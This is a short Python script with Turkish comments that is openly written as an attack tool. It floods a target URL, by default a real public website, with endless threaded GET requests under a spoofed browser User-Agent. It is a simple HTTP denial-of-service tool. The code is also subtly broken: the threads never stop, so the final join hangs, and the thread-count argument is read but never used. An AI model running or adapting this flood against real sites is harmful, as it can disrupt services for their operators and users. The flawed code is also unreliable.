import requests
import threading
import time
import sys
import os

# Hedef URL'yi ortam değişkeninden alıyoruz
TARGET_URL = os.getenv('TARGET_URL', 'https://www.google.com')

# Thread sayısını komut satırından alıyoruz
NUM_THREADS = int(os.getenv('THREADS', '10'))

def send_request():
    """
    Tek bir thread tarafından çalıştırılacak istek fonksiyonu.
    """
    while True:
        try:
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            }
            # GET isteği gönderiyoruz. 
            response = requests.get(TARGET_URL, headers=headers, timeout=2)
        except Exception:
            pass

def start_attack(duration_seconds):
    """
    Belirtilen süre boyunca thread'leri başlatır.
    """
    threads = []
    print(f"[+] Saldırı başlatılıyor: {TARGET_URL}")
    print(f"[+] Thread sayısı: {NUM_THREADS}")
    print(f"[+] Süre: {duration_seconds} saniye")

    for i in range(NUM_THREADS):
        t = threading.Thread(target=send_request)
        t.start()
        threads.append(t)

    # Belirtilen süre kadar bekle
    time.sleep(duration_seconds)

    # Thread'leri temizle
    print("[+] Saldırı süresi doldu. Thread'ler durduruluyor...")
    for t in threads:
        t.join()

    print("[+] İşlem tamamlandı.")

if __name__ == "__main__":
    # Süreyi ve thread sayısını komut satırından al
    if len(sys.argv) > 1:
        duration = int(sys.argv[1])
    else:
        duration = 60
    
    if len(sys.argv) > 2:
        threads = int(sys.argv[2])
    else:
        threads = 10
        
    start_attack(duration)
